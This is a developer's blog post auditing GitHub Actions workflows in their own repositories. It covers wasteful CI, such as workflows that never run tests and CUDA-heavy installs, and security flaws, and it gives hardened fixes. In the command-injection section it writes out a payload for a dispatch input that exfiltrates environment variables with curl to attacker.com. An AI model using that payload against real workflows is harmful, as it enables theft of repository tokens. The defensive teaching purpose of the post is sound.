---
layout: post
title: "Auditing my actions: How to burn 360 minutes without running tests"
author: Asif Sayyed
date: 2026-11-18
excerpt: Confessions from auditing 15 of my own repositories, uncovering fake CI tests, runaway PyTorch downloads, and continuous credential injection.
tags:
  - devops
  - ci-cd
  - github-actions
---
<style>
.post-header h1 {
    font-size: 35px;
}
.post pre,
.post code {
    background-color: #EEEEFF;
    font-size: 13px;
}
</style>

## What is this blog about? TL;DR

Over the past few weeks, I sat down with the GitHub CLI to audit workflows across 15 of my own repositories. Going into this exercise, I expected to find a few missing cache directories, maybe an outdated Node version, or a slightly slow installation step.

What I actually found was an entire catalog of bad decisions.

I found workflows that spent five minutes setting up virtual environments without ever executing a single test suite, Python pipelines downloading 2.5 GB of Nvidia CUDA wheels on headless CPU virtual machines, and workflow dispatch inputs concatenated directly into bash commands where anyone with trigger access could pop a reverse shell and steal my personal access tokens.

This post documents the worst anti-patterns I found across my repositories, why those mistakes happened, and how to write GitHub Actions workflows that do not waste compute or leak credentials.

## The Irony of CI/CD

We all know what CI/CD is supposed to mean: Continuous Integration and Continuous Deployment.

In my repositories, it turned out to mean something very different. CI was Continuous Credential Injection. CD was the Continuous Demolition of my hopes and dreams.

When you push code and see that green checkmark light up next to your commit hash, it gives you a warm feeling of safety. You tell yourself that you are practicing modern software engineering. You think your test suite passed, your types check out, and your release artifact is solid.

{% sidenote "green-badge-delusion" %} A green checkmark in GitHub Actions does not mean your software works. It only means the last command in your YAML file exited with status code 0. If your last command was echo "all good", GitHub happily paints the town green. {% endsidenote %}

In reality, GitHub Actions is a completely obedient execution environment. If you configure it to spin up a high-performance cloud runner, download gigabytes of machine learning libraries, print a success message, and exit without checking a single assertion, it will happily do that all day. And it will bill you for every minute of it.

Let us look at what was actually happening across these repositories, split by the major sins committed.

## 1. The Illusion of Testing (Continuous Inaction)

The first category of failure is the most embarrassing one: workflows that look like continuous integration on the surface, but accomplish nothing under the hood.

### Exhibit A: The test suite that stayed in bed

Take a look at `rule-of-5-visualiser`, an interactive visualization tool for C++ resource management. The repository had a workflow named `Python Application with Poetry`.

On paper, everything looked professional:
1. Check out the source code with Git.
2. Set up Python 3.10 and 3.11 in a matrix build.
3. Install Poetry via pip.
4. Install all production and development dependencies using `poetry install --with dev`.

And then? Nothing. The job ended right there.

{% raw %}
```yaml
    - name: Install dependencies
      run: poetry install --with dev

    # Notice anything missing here?
    # Like... pytest? Or any test runner at all?
```
{% endraw %}

{% sidenote "vacuous-truth" %} In logic, a vacuous truth is a statement that is true simply because the antecedent cannot be satisfied. In my CI pipeline, every build passed because zero assertions failed. You cannot fail a test you never ran. {% endsidenote %}

For months, every pull request on that repository proudly displayed a green check. The virtual machine spun up, Poetry downloaded packages from PyPI, the virtual environment was created, and the job exited with code 0. Not a single line of test code was ever executed.

### Exhibit B: Time-traveling action versions

In `SERPENT` and `WhatsNew`, I found workflows configured with actions from the future:

{% raw %}
```yaml
    steps:
      - uses: actions/checkout@v6
      - uses: actions/setup-python@v6
```
{% endraw %}

At the time of writing, version 6 of `actions/checkout` and `actions/setup-python` does not exist. The current release is v4 for checkout and v5 for setup-python.

Why did the workflow have `@v6`? Because at some point, during late-night configuration, I assumed major version numbers incremented faster than they actually do. When GitHub Actions encounters a non-existent tag on a public repository, the runner crashes immediately before a single step can run.

{% sidenote "tag-roulette" %} Referencing unpinned version tags or non-existent tags is like ordering food from a restaurant menu without checking if the dish is served. Best case, your order fails immediately. Worst case, someone creates that tag tomorrow and pushes code you never audited. {% endsidenote %}

## 2. Bandwidth Gluttony: Downloading the Whole Internet

GitHub Actions provides generous free runner tiers for public repositories. But treating cloud runners like an infinite buffet leads to pipelines that crawl.

### Exhibit A: The 2.5 GB CUDA Diet in WhatsNew

In `WhatsNew`, a project for summarizing release notes using small language models, the pull request workflow took nearly 3 minutes on every run. For a repository containing only a few hundred lines of Python, that duration made no sense.

When I checked the runner logs, one step was eating 80% of the clock: `uv sync`.

By default, when you declare a dependency on `torch` in a Python project without specifying an index, the package manager fetches the standard wheel from PyPI. The standard PyPI wheel for PyTorch includes full Nvidia CUDA runtimes, cuDNN binaries, and GPU kernels. That single wheel is roughly 2.5 GB of compressed binaries.

{% sidenote "cuda-on-cpu" %} A standard GitHub-hosted ubuntu-latest runner runs on a Microsoft Azure virtual machine without an Nvidia graphics card. Downloading 2.5 GB of GPU drivers onto a machine that cannot run GPU instructions is pure digital comedy. {% endsidenote %}

The runner spent two and a half minutes downloading CUDA drivers over the network onto a machine that only has a two-core CPU, just to run unit tests that execute on the CPU anyway.

### Exhibit B: The Dual-Toolchain Dance

Across multiple repositories, including `ghpm`, `backpocket`, and `doh`, I found this exact sequence copy-pasted into workflow files:

{% raw %}
```yaml
    steps:
      - uses: actions/checkout@v4

      - name: Set up Python
        uses: actions/setup-python@v5
        with:
          python-version: "3.11"

      - name: Install uv
        uses: astral-sh/setup-uv@v5
```
{% endraw %}

This is the equivalent of buying a train ticket and then renting a car to drive alongside the train.

`astral-sh/setup-uv` does not need `actions/setup-python`. `uv` can download, install, and manage Python versions directly from standalone toolchains. Running both actions in sequence adds four to eight seconds of redundant setup time on every build, downloading two separate Python environments to do the work of one.

{% sidenote "uv-standalone" %} Fun fact: uv does not use your system Python compiler. It downloads prebuilt, portable Python binaries built by the python-build-standalone project. It can fetch and unpack Python 3.12 in less than half a second, completely bypassing setup-python. {% endsidenote %}

### Exhibit C: The Missing Concurrency Brake

When you are fixing a typo on a pull request branch, you often push two or three commits in quick succession: first the fix, then a missed comma, then an updated readme.

In almost all 15 repositories, the workflows had no `concurrency` block defined.

If you push three commits within two minutes, GitHub Actions does not cancel the older runs. It queues up three separate runner instances and executes all three from start to finish. The first two runs are building and testing dead commits that will never be merged, consuming runner minutes and cluttering the pull request status list.

{% sidenote "billing-rounding" %} Fun fact: On private repositories, GitHub Actions rounds every job duration up to the nearest whole minute. If you trigger four redundant 12-second runs on four fast commits, GitHub bills four full minutes of compute for code you already discarded. {% endsidenote %}

### Exhibit D: Infinite Timeout Roulette

By default, if you do not set `timeout-minutes` on a GitHub Actions job, GitHub sets the limit to 360 minutes.

That is six whole hours.

If a script hangs on a database connection that never closes, or a tool prompts for interactive terminal input (`[y/N]`) inside a non-interactive shell, the runner will sit there quietly doing nothing for 360 minutes until GitHub finally pulls the plug.

## 3. Continuous Credential Injection: Security Nightmares

Performance problems cost time and electricity. Security holes cost sleep. This was the most uncomfortable part of the audit.

### Exhibit A: Arbitrary Command Injection in ghpm

In `ghpm`, I had a manual workflow dispatch pipeline designed to backfill historical metrics. It took two string parameters: `start_date` and `end_date`.

Here is how those inputs were passed to bash:

{% raw %}
```yaml
      - name: Run historical backfill
        run: |
          uv run code/src/backfill_history.py \
            --start-date "${{ inputs.start_date }}" \
            --end-date "${{ inputs.end_date }}"

      - name: Commit and push changes
        run: |
          git commit -m "chore(data): backfill (${{ inputs.start_date }} to ${{ inputs.end_date }})"
          git push origin main
```
{% endraw %}

Look closely at line 4 and line 9. The GitHub Actions expression {% raw %}`${{ inputs.start_date }}`{% endraw %} is evaluated before the shell script runs. It performs raw text substitution directly into the bash script body.

{% sidenote "injection-primer" %} When GitHub Actions evaluates an expression inside a run block, it does not pass the value as a separate argument. It generates a temporary script file where the literal characters of the input replace the expression syntax. If the input contains a semicolon or quotation mark, bash treats it as command syntax. {% endsidenote %}

If an authorized user, or a malicious actor with workflow trigger permissions, passes the following value into `start_date`:

`2026-01-01" && curl -s https://attacker.com/$(env | base64) #`

GitHub Actions replaces the string, breaking out of the double quotes. The bash interpreter executes the backfill, executes the curl command dumping all environment variables, and comments out the rest of the line. The repository had a personal access token stored in `secrets.PAT_TOKEN` with write access to multiple repositories. That token would have been sent straight to the attacker.

### Exhibit B: Exposing Secrets on the Process Table in DORA

In `DORA`, a deployment frequency calculator, the release workflow published built distributions to PyPI using `uv`:

{% raw %}
```yaml
      - name: Publish to PyPI
        run: uv publish --token ${{ secrets.PYPI_API_TOKEN }}
```
{% endraw %}

Passing secrets as command-line arguments is dangerous on shared environments. Any process running on the operating system can inspect the process arguments of sibling processes by reading `/proc/[pid]/cmdline` on Linux or running `ps aux`.

If any third-party action or dependency running in that container has a post-install hook or background task, it can read the full PyPI authentication token directly from the process table.

### Exhibit C: Baking Tokens into Git Remote URLs

In `Theseus`, the workflow needed to push generated JSON datasets back to the repository. To authenticate the push, the script updated the Git remote URL:

{% raw %}
```yaml
      - name: Push updates
        run: |
          git remote set-url origin https://x-access-token:${{ secrets.PAT_TOKEN }}@github.com/${{ github.repository }}.git
          git push origin main
```
{% endraw %}

When you embed a secret token directly inside a Git remote URL, Git stores that URL in `.git/config` on disk in plaintext.

If any subsequent command in the workflow fails and prints the Git remote configuration, or if an error message logs the failed URL during a network timeout, the personal access token gets dumped into the public GitHub Actions run log for anyone on the internet to read.

### Exhibit D: Mutable Tags and Unrestricted Permissions

Across all 15 repositories, third-party actions were pinned to major version tags like `@v4` or `@v5`.

A Git tag is mutable. The repository owner can delete the tag, move it to another commit, or be compromised by an attacker who force-pushes malicious code to that tag. When you run `uses: actions/checkout@v4`, you trust that `@v4` points to the code you think it does.

Furthermore, almost none of the workflow files defined top-level `permissions:`. When `permissions` is omitted, GitHub defaults to granting broad read and write permissions to the automatically generated `GITHUB_TOKEN`, allowing potential attackers to write to the repository, create issues, and push code if they find an injection vector.

---

## What is the Better Way?

Cleaning up this mess does not require complex infrastructure. It requires four concrete habits applied consistently to every workflow file.

### 1. Make Tests Actually Run and Pin Real Versions

If you set up an environment, run your assertions. In `rule-of-5-visualiser`, we fixed the pipeline by explicitly calling `pytest` inside the Poetry environment:

{% raw %}
```yaml
    - name: Run test suite
      run: poetry run pytest tests/
```
{% endraw %}

And for action tags, replace mutable tags and fictional `@v6` tags with immutable commit SHAs. You can leave a comment with the human-readable version next to the hash:

{% raw %}
```yaml
    steps:
      - name: Checkout repository
        uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262 # v4.2.2
```
{% endraw %}

### 2. Put Machine Learning on a CPU Diet

If your CI workflow only runs unit tests or builds documentation, you do not need 2.5 GB of Nvidia CUDA binaries.

In `WhatsNew`, we resolved the massive download penalty by instructing `uv` to use PyTorch's official CPU-only wheel index:

{% raw %}
```yaml
      - name: Install dependencies with CPU-only PyTorch
        run: |
          uv pip install torch --index-url https://download.pytorch.org/whl/cpu
          uv sync --frozen
```
{% endraw %}

{% sidenote "wheel-savings" %} Switching from standard PyTorch wheels to CPU-only wheels cuts the download size from 2,500 MB down to roughly 180 MB. That single change drops installation time from two and a half minutes to under fifteen seconds. {% endsidenote %}

Similarly, if you use `uv`, remove `actions/setup-python` entirely. Let `astral-sh/setup-uv` handle Python provisioning and caching in one step:

{% raw %}
```yaml
      - name: Set up uv
        uses: astral-sh/setup-uv@d4b2f3b6ecc6e67c4457f6d3e41ec42d3d0fcb86 # v5.1.0
        with:
          version: "0.6.14"
          enable-cache: true
```
{% endraw %}

### 3. Neutralize Command Injections with Environment Variables

Never interpolate raw expressions like {% raw %}`${{ inputs.something }}`{% endraw %} directly inside inline shell scripts.

Instead, map the expression to an environment variable in the step's `env` block, and reference the shell variable (`$START_DATE` or `"$START_DATE"`) inside the script body:

{% raw %}
```yaml
      - name: Run historical backfill
        env:
          START_DATE: ${{ inputs.start_date }}
          END_DATE: ${{ inputs.end_date }}
        run: |
          uv run code/src/backfill_history.py \
            --start-date "$START_DATE" \
            --end-date "$END_DATE"
```
{% endraw %}

When you pass inputs through `env`, the operating system sets the environment variable in memory. Bash never interprets characters inside the variable as shell syntax. If someone inputs a semicolon or backticks, Python receives those literal characters as a harmless string.

For secret tokens, never pass them via command-line flags. Most modern tools read secrets from standardized environment variables:

{% raw %}
```yaml
      - name: Publish to PyPI safely
        env:
          UV_PUBLISH_TOKEN: ${{ secrets.PYPI_API_TOKEN }}
        run: uv publish
```
{% endraw %}

The token stays in memory and never appears in `/proc` process arguments or CLI logs.

### 4. Cap Timeouts and Cancel Redundant Runs

Every job should have an explicit timeout, and every pull request workflow should cancel in-progress runs when new commits arrive:

{% raw %}
```yaml
concurrency:
  group: ${{ github.workflow }}-${{ github.ref }}
  cancel-in-progress: true

jobs:
  test:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    permissions:
      contents: read
```
{% endraw %}

If a test suite stalls, the runner terminates after 10 minutes instead of burning 360 minutes. And if you push three commits in 30 seconds, GitHub immediately kills the first two runs to focus all resources on the newest commit.

---

## Questions I Should Have Asked Myself

1. *Does this job actually run an assertion, or am I just admiring the package installer output?* (Installing packages without running tests is just cloud benchmarking).
2. *Can a user-controlled input break out of this bash string?* (Always use environment variables, never raw string interpolation).
3. *Am I downloading gigabytes of GPU binaries for a runner that does not have a GPU?* (Always pin CPU-only wheels on headless runners).
4. *What happens if this network call hangs forever?* (Always define `timeout-minutes`).

---

## Formalizing the Best Practices: The GitHub Actions Commandments

To keep myself and anyone reading this from repeating these mistakes, here is the hardened baseline checklist for every workflow:

- Declare minimal permissions explicitly. Add a top-level `permissions: contents: read` block to every workflow, granting additional scopes only to specific jobs that need them.
- Never interpolate expressions in shell scripts. Map {% raw %}`${{ github.event.* }}`{% endraw %} and {% raw %}`${{ inputs.* }}`{% endraw %} to `env:` keys, and reference them as shell variables.
- Keep secrets off the command line. Use tool-supported environment variables like `UV_PUBLISH_TOKEN` or `GH_TOKEN` instead of passing secrets through CLI flags.
- Set an aggressive timeout on every job. Default to `timeout-minutes: 10` or lower unless you have a legitimate long-running compile step.
- Cancel superseded runs on pull requests. Add a `concurrency` group with `cancel-in-progress: true` to prevent zombie builds.
- Use CPU wheels for machine learning packages. Use `--index-url https://download.pytorch.org/whl/cpu` to avoid downloading multi-gigabyte CUDA bundles.
- One toolchain installer is enough. If you use `uv`, let `setup-uv` manage Python. Do not run `setup-python` and `setup-uv` together.
- Pin actions to immutable commit SHAs. Protect against supply-chain attacks by referencing commit hashes and using Dependabot to track updates.

## Takeaways in Short

- Green badges can lie. Verify that your test runner actually executes and returns a non-zero exit code when an assertion breaks.
- Security lives in the plumbing. Workflow dispatch inputs and pull request titles are untrusted input. Treat them with the same caution as user input on a web form.
- Cloud minutes are not free. Uncapped timeouts, missing concurrency cancellations, and multi-gigabyte package downloads waste resources and slow down your feedback loop.

That is all from me. The workflows are audited, the fake tests are gone, and my credentials can finally sleep in peace. Peace out!
